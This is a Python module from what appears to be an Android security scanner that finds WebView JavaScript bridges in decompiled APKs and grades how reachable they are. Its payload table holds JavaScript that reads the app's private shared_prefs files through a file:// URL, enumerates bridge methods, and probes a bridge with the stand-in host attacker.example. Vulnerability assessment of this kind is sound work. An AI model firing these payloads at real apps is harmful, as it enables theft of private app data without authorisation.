"""WebView bridge enumeration (plan D2).

``addJavascriptInterface`` is reported by every scanner and rejected by most
programs, because a bridge is only a vulnerability when an *attacker-controlled
origin* can reach it. This module answers that question from the decompiled
sources instead of the DEX string table:

1. enumerate ``@JavascriptInterface`` methods and the name each bridge object is
   registered under
2. collect the WebView hardening switches that widen the blast radius
   (``setJavaScriptEnabled``, file-origin access, ``setAllowFileAccess``)
3. correlate with the reachability pass: does an exported component load
   external input into a WebView?

The output distinguishes *proven external reach* from *bridge present with no
proven origin*, so an agent can decide between "report with a JS payload" and
"needs a dynamic probe".
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field
from pathlib import Path
from typing import TYPE_CHECKING, Any

if TYPE_CHECKING:
    from collections.abc import Iterable

    from kestrel.mobile.apk_static import ApkStaticReport
    from kestrel.mobile.reachability import ReachabilityResult


_JS_INTERFACE_RE = re.compile(r"@JavascriptInterface")
_JS_METHOD_RE = re.compile(
    r"@JavascriptInterface\s*(?:@\w+(?:\([^)]*\))?\s*)*public\s+[\w<>\[\],.\s?]+\s+(\w+)\s*\(",
    re.MULTILINE,
)
_ADD_INTERFACE_RE = re.compile(
    r"addJavascriptInterface\s*\(\s*(new\s+[\w.$]+\(\)|[\w.$]+)\s*,\s*\"([^\"]+)\"\s*\)"
)
_CLASS_DECL_RE = re.compile(r"(?:class|interface)\s+(\w+)")

_HARDENING_PATTERNS: tuple[tuple[str, str], ...] = (
    (r"setJavaScriptEnabled\s*\(\s*true\s*\)", "javascript_enabled"),
    (r"setAllowFileAccess\s*\(\s*true\s*\)", "file_access_enabled"),
    (r"setAllowFileAccessFromFileURLs\s*\(\s*true\s*\)", "file_urls_to_other_files"),
    (r"setAllowUniversalAccessFromFileURLs\s*\(\s*true\s*\)", "file_urls_to_any_origin"),
    (r"setDomStorageEnabled\s*\(\s*true\s*\)", "dom_storage_enabled"),
)

_PAYLOADS: tuple[tuple[str, str], ...] = (
    (
        "read_file",
        "javascript:var x=new XMLHttpRequest();"
        "x.open('GET','file:///data/data/{package}/shared_prefs/',false);"
        "x.send();document.title=x.responseText;",
    ),
    (
        "bridge_enumeration",
        "javascript:for(var k in window){try{var o=window[k];"
        "if(o&&typeof o==='object'){for(var m in o){"
        "if(typeof o[m]==='function'){console.log('BRIDGE:'+k+'.'+m);}}}}catch(e){}}",
    ),
    (
        "intent_probe",
        "javascript:window.{bridge}.startActivityFromBridge('https://attacker.example/stryx-probe');",
    ),
)

_NOISE_METHODS = frozenset({"if", "for", "while", "switch", "return", "catch", "try"})


@dataclass(frozen=True)
class BridgeOccurrence:
    """One bridged object registered into a WebView."""

    class_name: str
    object_expression: str
    js_name: str
    methods: tuple[str, ...] = ()
    source_file: str | None = None
    hardening: tuple[str, ...] = ()

    def as_dict(self) -> dict[str, Any]:
        return {
            "class_name": self.class_name,
            "object_expression": self.object_expression,
            "js_name": self.js_name,
            "methods": list(self.methods),
            "source_file": self.source_file,
            "hardening": list(self.hardening),
        }


@dataclass(frozen=True)
class BridgeFinding:
    """A bridge plus the reachability verdict that decides its severity."""

    occurrence: BridgeOccurrence
    reachability: str  # external-input-reachable | bridge-only | hardened-out
    severity: str
    rationale: str
    evidence: tuple[str, ...] = ()
    payloads: tuple[tuple[str, str], ...] = field(default=())

    def as_dict(self) -> dict[str, Any]:
        return {
            "occurrence": self.occurrence.as_dict(),
            "reachability": self.reachability,
            "severity": self.severity,
            "rationale": self.rationale,
            "evidence": list(self.evidence),
            "payloads": [{"name": n, "javascript": j} for n, j in self.payloads],
        }


def _read(path: Path) -> str:
    try:
        return path.read_text("utf-8", "replace")
    except OSError:
        return ""


def _hardening_of(text: str) -> tuple[str, ...]:
    return tuple(label for pattern, label in _HARDENING_PATTERNS if re.search(pattern, text))


def _methods_of(text: str) -> tuple[str, ...]:
    methods = [match.group(1) for match in _JS_METHOD_RE.finditer(text)]
    if not methods and _JS_INTERFACE_RE.search(text):
        # Obfuscated declarations: fall back to the annotated method signature.
        for line in text.splitlines():
            stripped = line.strip()
            if "@JavascriptInterface" in stripped or not stripped.endswith("{"):
                continue
            if "(" in stripped and ")" in stripped:
                candidate = stripped.split("(")[0].split()[-1]
                if candidate and candidate not in _NOISE_METHODS:
                    methods.append(candidate)
    return tuple(dict.fromkeys(methods))


def _class_of(text: str, fallback: str) -> str:
    match = _CLASS_DECL_RE.search(text)
    return match.group(1) if match else fallback


def _reachable_components(result: ReachabilityResult | None) -> set[str]:
    if result is None:
        return set()
    return {
        signal.component
        for signal in result.signals
        if signal.sink == "webview_load_from_external_input"
    }


def _grade(
    reachable: bool,
    hardening: tuple[str, ...],
) -> tuple[str, str, str]:
    """Return ``(reachability, severity, rationale)`` for one bridge."""
    if reachable:
        wide_open = "file_urls_to_any_origin" in hardening
        return (
            "external-input-reachable",
            "critical" if wide_open else "high",
            (
                "An exported component loads attacker-controlled input into a WebView and this "
                "tree registers a JavaScript bridge, so the bridged methods are reachable from "
                "the attacker's page."
            ),
        )
    if hardening:
        return (
            "bridge-only",
            "medium",
            (
                "A bridge exists and WebView hardening is in place, but no exported component was "
                "proven to load an external origin. Needs a dynamic probe before it is claimed."
            ),
        )
    return (
        "hardened-out",
        "low",
        (
            "Bridge present without a proven external origin or weakening switch; most programs "
            "treat this as informational."
        ),
    )


def _payloads_for(package: str, js_name: str) -> tuple[tuple[str, str], ...]:
    return tuple(
        (name, js.replace("{package}", package).replace("{bridge}", js_name))
        for name, js in _PAYLOADS
    )


def _iter_source_files(root: Path) -> Iterable[Path]:
    for path in sorted(root.rglob("*")):
        if path.suffix in (".java", ".kt") and path.is_file():
            yield path


def _registered_findings(
    root: Path, report: ApkStaticReport, reachable: set[str]
) -> dict[tuple[str, str], BridgeFinding]:
    findings: dict[tuple[str, str], BridgeFinding] = {}
    for path in _iter_source_files(root):
        text = _read(path)
        if not text:
            continue
        registrations = list(_ADD_INTERFACE_RE.finditer(text))
        if not registrations:
            continue
        hardening = _hardening_of(text)
        methods = _methods_of(text) if _JS_INTERFACE_RE.search(text) else ()
        class_name = _class_of(text, path.stem)
        verdict, severity, rationale = _grade(bool(reachable), hardening)
        for match in registrations:
            expression, js_name = match.group(1).strip(), match.group(2)
            occurrence = BridgeOccurrence(
                class_name=class_name,
                object_expression=expression,
                js_name=js_name,
                methods=methods,
                source_file=str(path.relative_to(root)),
                hardening=hardening,
            )
            findings[(class_name, js_name)] = BridgeFinding(
                occurrence=occurrence,
                reachability=verdict,
                severity=severity,
                rationale=rationale,
                evidence=(
                    f"file={occurrence.source_file}",
                    f"js_name={js_name}",
                    f"methods={', '.join(methods) or 'none extracted'}",
                    f"hardening={', '.join(hardening) or 'none'}",
                ),
                payloads=_payloads_for(report.package_name, js_name),
            )
    return findings


def _unregistered_findings(root: Path) -> dict[tuple[str, str], BridgeFinding]:
    """Bridges declared but never registered in the decompiled tree."""
    findings: dict[tuple[str, str], BridgeFinding] = {}
    for path in _iter_source_files(root):
        text = _read(path)
        if not text or not _JS_INTERFACE_RE.search(text):
            continue
        methods = _methods_of(text)
        if not methods:
            continue
        class_name = _class_of(text, path.stem)
        occurrence = BridgeOccurrence(
            class_name=class_name,
            object_expression="(unresolved)",
            js_name="(unresolved)",
            methods=methods,
            source_file=str(path.relative_to(root)),
            hardening=_hardening_of(text),
        )
        findings[(class_name, "unresolved")] = BridgeFinding(
            occurrence=occurrence,
            reachability="bridge-only",
            severity="low",
            rationale=(
                "A @JavascriptInterface class exists but no addJavascriptInterface call was found "
                "in the decompiled tree (reflection or a library may register it)."
            ),
            evidence=(f"file={occurrence.source_file}", f"methods={', '.join(methods)}"),
        )
    return findings


def collect_bridges(
    sources_dir: str | Path,
    report: ApkStaticReport,
    reachability: ReachabilityResult | None = None,
) -> tuple[BridgeFinding, ...]:
    """Enumerate bridges in a decompiled tree and grade each one."""
    root = Path(sources_dir)
    if not root.is_dir():
        return ()
    findings = _registered_findings(root, report, _reachable_components(reachability))
    if not findings:
        findings = _unregistered_findings(root)
    ordered = sorted(findings.values(), key=lambda f: (f.severity, f.occurrence.class_name))
    return tuple(ordered)


def bridge_summary(findings: Iterable[BridgeFinding]) -> dict[str, Any]:
    items = list(findings)
    by_reachability: dict[str, int] = {}
    for item in items:
        by_reachability[item.reachability] = by_reachability.get(item.reachability, 0) + 1
    return {"total": len(items), "by_reachability": by_reachability}


def webview_hardening_of(apk_text: str) -> tuple[str, ...]:
    """Expose the switch scan for DEX-level callers."""
    return _hardening_of(apk_text)
